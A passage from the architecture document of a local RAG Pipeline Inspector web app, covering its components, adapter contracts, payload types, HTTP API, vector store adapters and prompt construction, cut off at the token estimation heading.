# RAG Pipeline Inspector — Software Architecture

| Field | Value |
|---|---|
| Document version | 1.1 |
| Date | 2026-12-22 |
| Source spec | *RAG Pipeline Inspector — Spec v1.0 (May 2026)*, Sola Samuel |
| Status | §1–§17 are implemented: release 0.1.0, plus the changes listed under Unreleased in `CHANGELOG.md`. §12.8 and §18–§20 are the design for milestones M6 and M7 and are not built yet. |
| Changes in 1.1 | Added §12.8 (outbound requests, local-only mode, content egress), §18 (remote retrieval pipelines and hybrid retrieval), §19 (provider-neutral generation) and §20 (research mode, optional), with decisions D-16 to D-37; additive notes in §1–§17; §12.6 corrected to WCAG 2.2 AAA. |
| Companion docs | [`product-backlog.json`](./product-backlog.json) · [`test-plan.json`](./test-plan.json) |

---

## 1. Purpose and scope

RAG Pipeline Inspector is a **local-first web application** that instruments every stage of a retrieval-augmented generation (RAG) pipeline — retrieval, prompt construction, generation and attribution — and exposes each stage for inspection in a three-panel UI. Its job is to turn "Claude hallucinated" into a concrete, diagnosable retrieval or prompt-construction problem.

This document defines:

- the system context, containers and components;
- the contracts between them (adapter interface, inspection payload, HTTP API);
- the algorithms that carry the engineering risk (score normalisation, attribution, embedding cache, client-side threshold filtering);
- cross-cutting concerns (configuration, security, errors, observability, performance);
- the decisions taken, including where this document deliberately **deviates from or corrects** the source spec (§13).

Three later sections extend the baseline. §18 extends the inspector from vector stores to remote retrieval pipelines that embed, fuse and pack on their own side and expose a read-only inspection API. §19 lets generation and attribution use an OpenAI-compatible model server as well as Claude. §20 describes an optional research mode.

**Out of scope for v1:** multi-user hosting, authentication, persistent server-side databases, writing to customer vector stores, and evaluation metrics beyond what is listed in the backlog.

### 1.1 Quality goals (ranked)

| # | Quality goal | What it means here |
|---|---|---|
| 1 | **Transparency / fidelity** | What the UI shows as "the prompt sent to Claude" must be byte-identical to what was sent. No hidden transformation. |
| 2 | **Time-to-first-insight** | From `git clone` to inspecting a query in < 5 minutes using the in-memory adapter and bundled sample data. Running a query against a connected store yields a full payload in < 30 s. |
| 3 | **Adapter extensibility** | Adding a new vector store = one new file implementing `VectorStoreAdapter` + one registry entry. No changes to orchestration or UI. |
| 4 | **Honesty about uncertainty** | Approximate outputs (token estimates, attribution) are labelled as approximate with a confidence indicator. |
| 5 | **Safety of customer data** | Runs on localhost; credentials never reach the browser or logs; read-only against customer stores. |

### 1.2 Constraints

- TypeScript end to end; React (Vite) frontend; Hono API server on port **3333**.
- Claude API for generation and attribution; from M6, also any OpenAI-compatible Chat Completions endpoint (§19).
- Retrieval sources: in-memory JSON, Chroma, Supabase pgvector, file directory; from M6, also remote retrieval pipelines over HTTP (§18; first profile JALINGO).
- Build budget of 3–4 evenings → favour simple, well-bounded components over infrastructure.

---

## 2. System context

```mermaid
flowchart LR
    U["Engineer (FDE / AI engineer)"] -->|browser, localhost| RPI["RAG Pipeline Inspector<br/>(local web app)"]
    RPI -->|Messages API| CL["Claude API<br/>(Anthropic)"]
    RPI -->|Embeddings API| EMB["Embedding provider<br/>(Voyage AI / OpenAI-compatible)"]
    RPI -->|HTTP| CH["Chroma<br/>(local or remote)"]
    RPI -->|"PostgREST rpc()"| SB["Supabase pgvector"]
    RPI -->|fs read| FS["Local files<br/>(.txt / .md / .json)"]
    RPI -->|HTTPS, bearer token| RP["Remote retrieval pipeline<br/>(inspection API, private network)"]
    RPI -->|Chat Completions| OAI["OpenAI-compatible model server<br/>(e.g. local llama-server)"]
```

| External system | Interaction | Direction | Notes |
|---|---|---|---|
| Claude API | Generation (`messages.create`, streaming), attribution pass 2, optional exact token counting | Outbound | API key server-side only |
| Embedding provider | Embed queries (adapters that embed on the inspector's side) and documents (file adapter) | Outbound | Pluggable — see §13, D-01 |
| Chroma | `collection.query()` | Outbound, read-only | Distance metric read from collection metadata |
| Supabase | `rpc("match_documents")` | Outbound, read-only | Requires user to install SQL function (§7.4) |
| Local filesystem | Read source docs; read/write embedding cache in `.rag-inspector/` | Local | Path confinement enforced |
| Remote retrieval pipeline (M6) | `GET /inspect/v1/health`, `POST /inspect/v1/search` | Outbound, read-only | Operator-configured URL; token from the environment; the remote side embeds the query (§18) |
| OpenAI-compatible model server (M6) | `POST /v1/chat/completions` (streaming); optional `POST /tokenize`, `GET /props` | Outbound | Operator-configured URL, usually loopback; generation and attribution pass 2 (§19) |

All outbound calls to operator-configured addresses follow one policy, and local-only mode refuses public ones (§12.8).

---

## 3. Container view

```mermaid
flowchart TB
    subgraph Browser
        WEB["apps/web<br/>React + Vite SPA<br/>(three-panel inspector)"]
    end
    subgraph "Node.js process (localhost:3333)"
        API["apps/server<br/>Hono HTTP API"]
        CORE["packages/core<br/>orchestration, adapters,<br/>embeddings, attribution"]
    end
    SHARED["packages/shared<br/>types, zod schemas,<br/>prompt builder, normaliser,<br/>token estimator, histogram"]
    CACHE[(".rag-inspector/<br/>embeddings-cache.json")]

    WEB -- "HTTP JSON / SSE" --> API
    API --> CORE
    WEB -. imports .-> SHARED
    CORE -. imports .-> SHARED
    CORE --> CACHE
```

### 3.1 Why a `shared` package

Two features require the frontend to reproduce server logic **exactly**:

- the **threshold slider** recomputes the included chunk set, the chunks block and the token estimate client-side (spec §3.4);
- the **template editor** re-renders the prompt preview client-side without re-querying (spec Commit 3).

If the frontend re-implemented the prompt builder, the preview would drift from what is actually sent. Therefore the prompt builder, token estimator, score normaliser and histogram builder are **pure functions in `packages/shared`**, imported by both server and web. This is the single most important structural decision for fidelity (quality goal #1).

### 3.2 Repository layout

```
rag-pipeline-inspector/
├── apps/
│   ├── server/                 # Hono app: routes, middleware, config bootstrap
│   │   └── src/
│   │       ├── index.ts        # serve() on 127.0.0.1:3333
│   │       ├── app.ts          # Hono app factory (testable without listening)
│   │       ├── routes/         # query.ts, adapters.ts, health.ts, config.ts
│   │       └── middleware/     # error handler, request id, logging, cors
│   ├── cli/                    # published package: bundles server + built web UI (§12.7)
│   └── web/                    # React + Vite
│       └── src/
│           ├── App.tsx
│           ├── api/            # typed client for the server
│           ├── state/          # inspection reducer, history store
│           ├── components/
│           │   ├── QueryBar/
│           │   ├── ChunksPanel/      # ScoreBar, Histogram, ThresholdSlider, RejectedSection
│           │   ├── PromptPanel/      # SectionedPrompt, TokenBreakdown, TemplateEditor, OrderingViz
│           │   ├── ResponsePanel/    # AttributedText, ConfidenceLegend
│           │   ├── Compare/
│           │   └── History/
│           └── styles/
├── packages/
│   ├── shared/                 # zero-dependency (except zod) pure TS
│   │   └── src/
│   │       ├── types.ts        # RetrievedChunk, InspectionPayload, ...
│   │       ├── schemas.ts      # zod schemas mirroring types (runtime validation)
│   │       ├── normalise.ts
│   │       ├── prompt-builder.ts
│   │       ├── tokens.ts
│   │       ├── histogram.ts
│   │       ├── pack.ts             # M6: packToBudget (§18.8)
│   │       ├── token-count.ts      # M6: TokenFigure and counters (§19.3)
│   │       └── sentences.ts    # sentence segmentation shared by attributor + UI
│   └── core/                   # server-only logic (has network/fs deps)
│       └── src/
│           ├── adapters/       # in-memory.ts, chroma.ts, supabase.ts, file-directory.ts, registry.ts
│           │                   # M6: remote-pipeline.ts, profiles/ (index.ts, jalingo-v1.ts) (§18)
│           ├── net/            # M6: guarded-fetch.ts, endpoint.ts (§12.8)
│           ├── embeddings/     # provider interface, voyage.ts, openai-compatible.ts, cache.ts
│           ├── generation/     # claude-client.ts; M6: provider.ts, factory.ts, openai-chat.ts (§19)
│           ├── attribution/    # substring-pass.ts, llm-pass.ts, merge.ts
│           ├── chunking/       # paragraph-chunker.ts
│           └── pipeline.ts     # runInspection(): the orchestrator
├── fixtures/                   # sample in-memory JSON, sample docs dir; M6: remote-pipeline/ (§18.14)
├── sql/match_documents.sql
├── docs/
└── .rag-inspector/             # runtime cache (gitignored)
```

Tooling: **pnpm workspaces**, TypeScript `strict`, **Vitest** (unit/integration), **Playwright** (E2E), **MSW** for HTTP mocking in web tests, ESLint + Prettier, GitHub Actions CI.

---

## 4. Component view (server)

| Component | Module | Responsibility | Depends on |
|---|---|---|---|
| HTTP layer | `apps/server/routes/*` | Parse + validate requests (zod), call pipeline, map errors to HTTP | `core/pipeline`, `shared/schemas` |
| Pipeline orchestrator | `core/pipeline.ts` | Run the 9-step query flow (§5), time each stage, assemble `InspectionPayload` | all below |
| Adapter registry | `core/adapters/registry.ts` | Hold configured adapter instances by id; lazy `connect()`; expose capabilities | adapters |
| Vector store adapters | `core/adapters/*.ts` | Implement `VectorStoreAdapter`; translate store-native results to `RetrievedChunk` | embeddings, `shared/normalise` |
| Embedding client | `core/embeddings/*` | `EmbeddingProvider` interface; batching, retry, dimension reporting | provider SDK / fetch |
| Embedding cache | `core/embeddings/cache.ts` | Content-addressed disk cache; atomic writes | fs |
| Chunker | `core/chunking/paragraph-chunker.ts` | Paragraph split with min/max length bounds | — |
| Prompt builder | `shared/prompt-builder.ts` | Deterministic prompt assembly with section offsets | — |
| Token estimator | `shared/tokens.ts` | ~4 chars/token approximation per section; optional exact count via Claude `count_tokens` (server) | — |
| Claude client | `core/generation/claude-client.ts` | Streaming generation, usage capture, retries, timeouts | `@anthropic-ai/sdk` |
| Chunk attributor | `core/attribution/*` | Two-pass sentence → chunk mapping with confidence | Claude client, `shared/sentences` |
| Config loader | `apps/server/config.ts` | Load + validate env / `rag-inspector.config.json` | zod |
| Remote pipeline adapter (M6) | `core/adapters/remote-pipeline.ts`, `core/adapters/profiles/*` | Implement `VectorStoreAdapter` over a remote inspection API; map stage lists to `RetrievedChunk` with provenance; no embedding (§18) | guarded fetch, `shared/normalise`, `shared/pack` |
| Guarded fetch and endpoint classes (M6) | `core/net/guarded-fetch.ts`, `core/net/endpoint.ts` | The outbound request policy: one allowed origin, no redirects, body cap, timeout; classify an endpoint as loopback, private or public (§12.8) | fetch |
| Packer (M6) | `shared/pack.ts` | Deterministic pack-to-budget used by the UI preview, the conformance check and the fake server (§18.8) | — |
| Generation providers (M6) | `core/generation/*` | `GenerationProvider` interface; Claude provider wrapping the Claude client; OpenAI-compatible Chat Completions provider with its tokeniser and structured-output caller (§19) | Claude client, guarded fetch, `shared/stream` |
| Token counts (M6) | `shared/token-count.ts` | `TokenFigure` with its source; one counter per question (§8.5, §19.3) | — |

### 4.1 Component view (web)

| Component | Responsibility |
|---|---|
| `QueryBar` | Query text, adapter selector, topK, threshold, Run button, run state; Budget (tokens) in place of Top K and Threshold when the adapter selects by budget (§18.9) |
| `ChunksPanel` | Accepted chunk list (score bar, source, first 100 chars, expand to full text + metadata + raw score), histogram, threshold slider, collapsed "Below threshold" section; for budget-selecting adapters: budget slider, packing meter, stage table, provenance per chunk and a collapsed "Dropped by the packer" section (§18.9) |
| `PromptPanel` | Template editor, sectioned prompt (system / chunks / query coloured and boundary-marked), per-section token breakdown, ordering visualisation, "preview differs from executed prompt" banner; notes for remote runs and for the chat-template boundary (§18.3, §19.2.1) |
| `ResponsePanel` | Response text with sentence-level attribution colouring, hover → chunk, null-attribution gray, confidence → opacity, "attribution is approximate" disclaimer, model + token usage |
| `Compare` | Side-by-side runs (evening 4); a side is adapter, selection and generation provider (§18.9, §19.5) |
| `History` | Last 10 payloads in `localStorage` (evening 4) |
| `state/inspection` | `useReducer` store: `{ payload, threshold, template, status, error }`, plus `budgetTokens` for budget-selecting adapters + derived selectors (memoised) |

State management uses React state + `useReducer` + context. No Redux (spec). Derived values (filtered chunks, rebuilt prompt, token counts) are computed with `useMemo` from `payload + threshold + template` — never stored — so they cannot go stale.

---

## 5. Runtime view — query flow

```mermaid
sequenceDiagram
    autonumber
    participant UI as React UI
    participant API as Hono /query
    participant P as Pipeline
    participant E as EmbeddingProvider
    participant A as Adapter
    participant PB as PromptBuilder
    participant C as Claude API
    participant AT as Attributor

    UI->>API: POST /query {query, adapterId, topK, threshold, systemPromptTemplate}
    API->>API: zod validate → 400 on failure
    API->>P: runInspection(req)
    P->>A: search(query, {topK, threshold, includeRejected:true})
    A->>E: embed(query)
    E-->>A: number[]
    A-->>P: RetrievedChunk[] (normalised, rejected flagged)
    Note over P: searchDurationMs recorded
    P->>PB: build(template, acceptedChunks, query)
    PB-->>P: {systemPrompt, chunksBlock, userQuery, fullPrompt, sections, tokenEstimate}
    P->>C: messages.stream(system, user)
    C-->>P: text deltas … final usage
    Note over P: generationDurationMs recorded
    P->>AT: attribute(response, acceptedChunks)
    AT-->>P: Attribution[]
    P-->>API: InspectionPayload
    API-->>UI: 200 JSON
    UI->>UI: render 3 panels, then slider/template edits recompute client-side
```

Steps 5 and 6 (`A->>E: embed(query)`) are internal to adapters that embed on the inspector's side; the pipeline itself has no embedding stage. A `remote-pipeline` adapter has no embedding provider and replaces them with one call to the remote inspection API (§18.1, §18.4). From M6 the participant "Claude API" is whichever generation provider the run uses (§19.1).

### 5.1 Stage contract and failure behaviour

The pipeline is **fail-soft after retrieval**: the inspector's purpose is diagnosis, so partial payloads are more valuable than a generic 500.

| Stage | On failure | Payload effect |
|---|---|---|
| Validation | 400 `VALIDATION_ERROR` | none |
| Adapter connect | 502 `ADAPTER_CONNECT_FAILED` | none |
| Query embedding / search | 502 `RETRIEVAL_FAILED`; remote pipeline failures map per §18.13 | none |
| Prompt build | 500 `PROMPT_BUILD_FAILED` (programming error) | none |
| Generation | 200 with `response.error` set | chunks + prompt still returned |
| Generation not allowed by the content egress rule (§12.8.4) | not run; 200 with `response.skipped` | chunks + prompt returned; `attributionStatus: "skipped"` |
| Prompt over the provider's context window (§19.3) | not sent; 200 with `response.error` (`GENERATION_FAILED`) | chunks + prompt still returned |
| Attribution pass 2 | 200 with `attribution` from pass 1 only and `attributionStatus: "partial"` | everything else intact |
| Attribution parse failure | same as above, with warning | — |

Each stage is wrapped in a timer; durations go into `metadata.timings` (superset of the spec's `searchDurationMs` / `generationDurationMs`).

### 5.2 Streaming

Spec step 6 streams the Claude response but step 8 returns a single payload. v1 resolves this as:

- **`POST /query`** — server consumes the stream internally (avoids SDK HTTP timeouts on long outputs) and returns one JSON `InspectionPayload`. This is the MVP contract.
- **`POST /query/stream`** (backlog, should-have) — Server-Sent Events: `retrieval` → `prompt` → `delta`* → `generation_done` → `attribution` → `done`. Lets the UI paint panels 1 and 2 before generation completes.

Both endpoints share `runInspection()`; the streaming variant passes an event sink.

Event data (types and the client-side assembler live in `shared/stream.ts`):

| Event | Data |
|---|---|
| `retrieval` | `id`, `createdAt`, `query`, resolved `request`, `retrievedChunks`, adapter metadata (including `pipeline` for remote pipeline runs), `searchDurationMs`, `scoreHistogram`, search warnings |
| `prompt` | `prompt` (the exact prompt that will be sent), prompt warnings |
| `delta` | `text` — one streamed text fragment |
| `generation_done` | the response without attribution (including `error` when generation failed), `generationDurationMs`, generation warnings, and the provider that generated (`generation`, as in `metadata.generation`, §19.1) |
| `attribution` | `attribution`, `attributionStatus`, `attributionDurationMs`, attribution warnings |
| `done` | the complete `InspectionPayload`, identical to what the events assemble to |
| `error` | the error envelope's `error` object; the stream then closes |

Request validation fails before the stream opens, as a normal JSON 400. A client disconnect aborts the pipeline's signal, which cancels the Claude stream. The web client prefers the stream and assembles a provisional payload, so Panels 1 and 2 render after retrieval and Panel 3 grows with each delta.

---

## 6. Data model and contracts

All types live in `packages/shared/src/types.ts`, with matching zod schemas in `schemas.ts` that are used to validate (a) incoming requests on the server, (b) server responses in web tests, and (c) imported JSON (in-memory files, exported payloads).

### 6.1 Adapter interface

```ts
type DistanceMetric = "cosine_similarity" | "cosine_distance" | "l2" | "inner_product";

interface AdapterConfig {
  id: string;                         // user-chosen, e.g. "acme-docs-chroma"
  kind: "in-memory" | "chroma" | "supabase" | "file-directory"
      | "remote-pipeline";            // M6, §18
  options: Record<string, unknown>;   // kind-specific, validated by each adapter's zod schema
}

interface AdapterCapabilities {
  nativeMetric: DistanceMetric;
  supportsRejected: boolean;          // can return below-threshold candidates
  maxTopK: number;
  embeddingDimensions?: number;
}

interface VectorStoreAdapter {
  readonly name: string;
  readonly kind: AdapterConfig["kind"];
  connect(config: AdapterConfig): Promise<void>;          // parse config, test connectivity, idempotent
  search(query: string, options: SearchOptions, context?: SearchContext): Promise<RetrievedChunk[]>;
  capabilities(): AdapterCapabilities;
  dispose?(): Promise<void>;
}

interface SearchContext {
  warn: (message: string) => void;   // adds to the payload's warnings, deduplicated per run
  signal?: AbortSignal;
}

interface SearchOptions {
  topK: number;            // accepted chunks to keep (default 5, 1..50)
  threshold: number;       // 0..1 on the normalised scale (default 0.7)
  includeRejected: boolean;
  candidateMultiplier?: number;  // over-fetch factor for rejected visibility (default 3)
}

interface RetrievedChunk {
  id: string;
  text: string;
  score: number;           // normalised 0..1, 1 = most similar; for a fused ranking, the best candidate of the run (§18.6)
  rawScore: number;        // store-native value
  rawMetric: DistanceMetric;
  rank: number;            // 1-based rank by score among all candidates
  source: string;          // filename, URL or document id
  metadata: Record<string, unknown>;
  rejected: boolean;       // score < threshold (strict); or dropped by a remote packer (§18.7)
}
```

`SearchContext` is the third parameter of `search()` in the code of release 0.1.0; version 1.0 of this document left it out.

M6 adds optional members to these types for remote pipelines: `ScoreMetric`, the `queryEmbedding`, `selection`, `budget` and `stages` capabilities, `SearchOptions.budgetTokens`, `SearchContext.reportPipeline` and `RetrievedChunk.provenance`. They are listed in §18.5. An adapter that sets none of them is a threshold-selecting vector store, exactly as described here.

**Adapter invariants** (enforced by a shared contract test suite run against every adapter — see test plan `TS-ADAPTER-CONTRACT`). These are the invariants for `selection: "threshold"`, the default. §18.5 gives the set for `selection: "budget"`: 1, 2, 5, 6 and 7 hold unchanged, 3 and 4 are replaced by 3′ and 4′, and 8 is added.

1. Returned chunks are sorted by `score` descending; `rank` is 1..n.
2. `score ∈ [0, 1]`, finite, never `NaN`.
3. `rejected === (score < threshold)`.
4. At most `topK` chunks have `rejected === false`. Accepted chunks beyond `topK` are not returned as rejected — they are dropped (rejection means *below threshold*, not *beyond topK*).
5. If `includeRejected` is false, no rejected chunks are returned.
6. `id` is unique within one result set.
7. Errors are thrown as `AdapterError { code, adapterKind, cause }`, never raw driver errors.

### 6.2 Query request

```ts
interface QueryRequest {
  query: string;                    // 1..4000 chars
  adapterId: string;
  topK?: number;                    // default 5
  threshold?: number;               // default 0.7
  systemPromptTemplate?: string;    // default template; must contain {{chunks}} or chunks are appended
  model?: string;                   // default from config; from M6 a provider id, a bare id meaning Claude (§19.1)
  maxTokens?: number;               // default 1024
  chunkOrdering?: "score" | "document" | "reverse_score"; // default "score"
                                    // M6 adds "pipeline" (pack order), the default for budget-selecting adapters (§18.7)
  budgetTokens?: number;            // M6: budget-selecting adapters only; default = the remote pipeline's; 1..32 000
  attribution?: { enabled: boolean; llmPass: "auto" | "always" | "never" }; // default {true, "auto"}
}
```

### 6.3 Inspection payload

Superset of spec §2.4. Fields marked *(added)* are additions with rationale.

```ts
interface InspectionPayload {
  schemaVersion: "1" | "2";                 // (added) export/import compatibility; "2" from M6, see below
  id: string;                               // (added) uuid, for history/compare
  createdAt: string;                        // (added) ISO-8601
  query: string;
  request: Required<Omit<QueryRequest, "query">>; // (added) exact params used — needed to detect preview drift
  retrievedChunks: RetrievedChunk[];        // including rejected
  prompt: {
    systemPrompt: string;
    chunksBlock: string;
    userQuery: string;
    userMessage: string;                    // (added) exact user message content sent to Claude
    fullPrompt: string;                     // canonical rendering of system + user, see §8.1
    sections: PromptSection[];              // (added) offsets for highlighting
    tokenEstimate: number;
    tokenBreakdown: { system: number; chunks: number; query: number }; // (added)
    includedChunkIds: string[];             // (added) order as injected
    tokenCount?: TokenFigure;               // (v2) counted prompt size with its source, §19.3
  };
  response: {
    text: string;
    model: string;
    inputTokens: number;
    outputTokens: number;
    stopReason: string | null;              // (added) e.g. "max_tokens" explains truncation
    attribution: Attribution[];
    attributionStatus: "complete" | "partial" | "skipped" | "failed"; // (added)
    error?: { code: ErrorCode; message: string; hint?: string }; // (added) fail-soft generation
    skipped?: { reason: "adapter_retrieval_only" | "provider_not_private" }; // (v2) §12.8.4
  };
  metadata: {
    adapterName: string;
    adapterKind: string;                    // (added)
    nativeMetric: DistanceMetric;           // (added)
    searchDurationMs: number;
    generationDurationMs: number;
    attributionDurationMs: number;          // (added)
    scoreHistogram: number[];               // length 10, buckets [0,0.1),…,[0.9,1.0]
    warnings: string[];                     // (added) e.g. "embedding dimension mismatch", "token estimate is approximate"
    pipeline?: RetrievalPipelineInfo;       // (v2) remote pipeline runs, §18.5
    generation?: { providerId: string; endpointClass: string; /* … */ }; // (v2) §19.1
  };
}

interface PromptSection {
  kind: "system" | "chunks" | "chunk" | "query";
  start: number; end: number;               // offsets into prompt.fullPrompt
  chunkId?: string;
  tokenEstimate: number;
}

interface Attribution {
  sentence: string;
  sentenceIndex: number;
  start: number; end: number;               // offsets into response.text
  chunkIndex: number | null;                // index into prompt.includedChunkIds (spec field)
  chunkId: string | null;                   // (added) stable reference
  method: "substring" | "llm" | "none";
  confidence: number;                       // 0..1, drives opacity in UI
  matchedSpan?: string;                     // substring pass evidence
}
```

**Schema version 2 (M6).** Version 2 is version 1 plus optional members only: the four marked `(v2)` above, `request.budgetTokens`, and `provenance` on each chunk (§18.5). `metadata.nativeMetric` and `rawMetric` may also be `"rank_fusion"`, and `scoreHistogram` then counts relative fused scores. From M6 every run is written as `"2"`; version 1 files are still read. `schemaVersion` is the one version number for every file the inspector writes (§18.10). The run's `id` is also its trace id (§12.8.5).

### 6.4 HTTP API

| Method | Path | Purpose | Success | Errors |
|---|---|---|---|---|
| `GET` | `/health` | Liveness + config sanity (API keys present, adapters configured); from M6 also `localOnly` and each endpoint's class (§12.8.3) | 200 | — |
| `GET` | `/adapters` | List configured adapters, kind, connection status, capabilities (from M6 including selection rule and budget range, §18.5); `remote-pipeline` adapters list `tokenEnv` and `tokenSet`, never the token | 200 | — |
| `POST` | `/adapters/:id/connect` | Force (re)connect / test connection | 200 | 404, 502 |
| `GET` | `/config/defaults` | Default template, topK, threshold, model | 200 | — |
| `POST` | `/query` | Run full inspection | 200 `InspectionPayload` | 400, 404, 502, 504 |
| `POST` | `/query/stream` | SSE variant | 200 `text/event-stream` | as above |
| `POST` | `/tokens/count` | Optional exact token count via Claude `count_tokens`; from M6 via the configured provider's counter (§19.3) | 200 | 502 |

Error envelope (all non-2xx):

```json
{ "error": { "code": "ADAPTER_CONNECT_FAILED", "message": "Chroma at http://localhost:8000 unreachable", "requestId": "…", "details": {} } }
```

Error codes: `VALIDATION_ERROR`, `ADAPTER_NOT_FOUND`, `ADAPTER_CONNECT_FAILED`, `RETRIEVAL_FAILED`, `EMBEDDING_FAILED`, `EMBEDDING_DIMENSION_MISMATCH`, `GENERATION_FAILED`, `UPSTREAM_TIMEOUT`, `RATE_LIMITED`, `HOST_NOT_ALLOWED` (403, `Host` header not on the allowlist), `NOT_FOUND` (404, no such route or file), `INTERNAL_ERROR`.

M6 adds two codes: `ORIGIN_NOT_ALLOWED` (403, an `Origin` header that is neither same-origin nor in `corsOrigins`) and `LOCAL_ONLY_VIOLATION` (403, a request that would send content to a public endpoint under local-only mode, §12.8.3). `POST` routes also require `Content-Type: application/json`; anything else is `415 VALIDATION_ERROR` before the body is parsed (§12.2, D-25). A `POST` with no body, such as `/adapters/:id/connect`, needs no `Content-Type`. Remote pipelines add no codes and no routes (D-26).

Research mode (§20, optional) adds routes under `/research/*`. They are registered only when research mode is on and are `404 NOT_FOUND` otherwise; `GET /config/defaults` then also carries `research: true`. They add no error codes: a refused target is `400 VALIDATION_ERROR` (§20.1).

---

## 7. Vector store adapters

### 7.1 In-memory adapter

- **Input:** JSON file `Array<{ id, text, source, embedding: number[], metadata? }>`, validated by zod on load.
- **Search:** embed query → cosine similarity against every chunk (brute force, O(n·d); fine up to ~50k chunks) → normalise (`cosine_similarity`) → sort → split accepted/rejected.
- **Checks:** all embeddings share one dimension; query embedding dimension equals it, else `EMBEDDING_DIMENSION_MISMATCH` with both numbers in the message (this is a top real-world RAG failure, so it must be explicit).
- Pre-computes vector norms at load time.

### 7.2 Chroma adapter

- `chromadb` npm client (v3); options `{ url, collection, tenant?, database?, headers?, embedVia: "provider" (default) | "server" }`. `connect()` sends a heartbeat, then opens the collection; a missing collection error lists the available ones.
- **Metric discovery:** read `collection.configuration.hnsw.space` (Chroma ≥ 1.0; `spann.space` on Chroma Cloud), falling back to legacy `collection.metadata["hnsw:space"]`, else `l2`. Chroma's `query()` returns **distances**, not similarities, for every space — see §13, D-03.
  - `cosine` → `cosine_distance` (sim = 1 − d); `rawScore` is the distance
  - `l2` → `l2` (squared L2 in Chroma, normalised with `squared: true`)
  - `ip` → Chroma distance = 1 − dot → `rawScore` is converted back to the dot product, then `inner_product`
- Over-fetch `nResults = topK × candidateMultiplier`; include `documents`, `metadatas`, `distances`.
- `source` resolved from metadata keys in order: `source`, `filename`, `url`, `doc_id`, else chunk id.

### 7.3 Supabase pgvector adapter

- `@supabase/postgrest-js` (the PostgREST client `supabase-js` uses for `rpc()`; auth, storage and realtime are not needed); options `{ url, key, rpcName = "match_documents", embeddingDimensions, scoreMapping = "clamp" }`. `connect()` probes the function with a zero vector and `match_count: 1`, which checks reachability, the key and the function signature together. **Service-role keys** (a JWT whose `role` is `service_role`, or an `sb_secret_` key) **are accepted but warned about** in every run's warnings; anon key + RLS read policy is recommended.
- Errors: `PGRST202` (function missing) → hint at `sql/match_documents.sql`; vector size errors → `EMBEDDING_DIMENSION_MISMATCH`; invalid key → anon-key hint. The query embedding's size is checked against `embeddingDimensions` before the RPC is called.
- Calls `rpc(rpcName, { query_embedding, match_threshold: -1, match_count: topK × candidateMultiplier })`.
  - `match_threshold: -1` (not `0` as in the spec) so negative cosine similarities are not silently excluded (§13, D-04).
- The `similarity` column is cosine similarity in [−1, 1]. By default the adapter maps it with `cosine_similarity` (clamp to [0, 1]) for parity with Chroma's cosine space. `scoreMapping: "rescale"` switches to `(s + 1) / 2`. Clamp is the default because rescaling makes an unrelated chunk (sim 0) look 0.5-relevant and misleads threshold tuning.
- Thresholding done in the adapter, not in SQL, so rejected chunks are visible.

### 7.4 Required SQL (shipped as `sql/match_documents.sql` with the table, HNSW index and anon RLS read policy; referenced in README)

```sql
create or replace function match_documents(
  query_embedding vector(1536),   -- MUST equal your embedding model's dimension
  match_threshold float,
  match_count int
)
returns table (id bigint, content text, metadata jsonb, similarity float)
language sql stable
as $$
  select id, content, metadata,
         1 - (embedding <=> query_embedding) as similarity
  from documents
  where 1 - (embedding <=> query_embedding) > match_threshold
  order by embedding <=> query_embedding   -- order by distance so the index is usable
  limit match_count;
$$;
```

Change from spec: `ORDER BY embedding <=> query_embedding` instead of `ORDER BY similarity DESC` — equivalent ordering but lets pgvector use an HNSW/IVFFlat index.

### 7.5 File directory adapter

- Options `{ root, include = ["**/*.txt", "**/*.md"], chunking: { minChars: 100, maxChars: 500 }, maxFileBytes = 5 MB }`. A relative `root` resolves against the config file's directory.
- **Path confinement:** `root` resolved with `realpath`; every file path must stay under it (no symlink escape). Hidden dirs and `.rag-inspector/` excluded. Every skipped file (symlink escape, hidden path, wrong extension, over the size limit) is reported in the run's warnings.
- **Chunking (paragraph strategy):**
  1. Normalise line endings (`\r\n` → `\n`), split on `/\n{2,}/`, trim.
  2. Merge consecutive paragraphs shorter than `minChars` with the next until ≥ `minChars`.
  3. Split paragraphs longer than `maxChars` on sentence boundaries (`shared/sentences`), falling back to hard split at `maxChars` on whitespace.
  4. A trailing fragment < `minChars` merges into the previous chunk if the result ≤ `maxChars × 1.2`, else stands alone.
  5. Chunk id = `${relativePath}#${ordinal}`; metadata `{ path, ordinal, charStart, charEnd }`.
- Embeds via the cache (§9). Index built lazily on first `connect()` and held in memory; a `reindex` call re-scans (only changed content re-embeds thanks to content addressing).
- Search is then identical to the in-memory adapter (shared `BruteForceIndex`).

### 7.6 Remote pipeline adapter (M6)

Not a vector store: the remote side embeds, ranks, fuses and packs, and the adapter reports the result. See §18.

---

## 8. Prompt construction

### 8.1 Message structure

Claude's Messages API takes `system` and `messages[]` separately, so "the full prompt" is really two strings. To honour quality goal #1:

- `prompt.systemPrompt` → sent verbatim as `system`.
- `prompt.chunksBlock + "\n\n" + prompt.userQuery` → sent verbatim as the single `user` message, **unless** the template places `{{chunks}}` in the system prompt, in which case the chunks block is inside `system`.
- `prompt.fullPrompt` = canonical rendering: `"[SYSTEM]\n" + system + "\n\n[USER]\n" + user`. The UI marks the system/user boundary at this point. A unit test asserts the request body sent to the SDK equals the parts of `fullPrompt`.

For an OpenAI-compatible provider (M6) the same two strings are sent as the `system` and `user` messages, with the same test; what the server's chat template does next is outside the guarantee and is stated in the UI (§19.2.1).

### 8.2 Template

Default template (editable in UI):

```
You are a helpful assistant. Answer the user's question using only the context below.
If the context does not contain the answer, say so.

<context>
{{chunks}}
</context>
```

Placeholders: `{{chunks}}`, `{{query}}` (optional; if absent the query is the user message). Unknown `{{x}}` placeholders are left literally and produce a warning. Rendering is pure string replacement (no eval, no HTML).

The editor (`TemplateEditor`, debounced 100 ms) lints as you type with `shared/template-lint.ts`: unknown placeholders with a "did you mean" suggestion (edit distance ≤ 2), a missing `{{chunks}}` (chunks then go to the user message), and instructions that contradict using the context ("ignore the context", "answer from your own knowledge"), which are also marked in Panel 2's system text. The edited template persists in `localStorage` and is sent with every run; reverting drift remounts the editor so a pending edit cannot resurface.

### 8.3 Chunk block format

```
[Source: handbook/refunds.md] (chunk 1, score 0.83)
<chunk text>

[Source: faq.txt] (chunk 2, score 0.78)
<chunk text>
```

The `(chunk n, score s)` suffix is toggleable (`includeScoresInPrompt`, default off — scores in the prompt can bias the model; showing the option is itself diagnostic).

### 8.4 Ordering strategies

`score` (default), `reverse_score` (most relevant last — tests recency bias), `document` (by `source` then `metadata.ordinal`). The ordering visualisation renders injected position vs. score rank so non-score ordering is obvious.

### 8.5 Token estimation

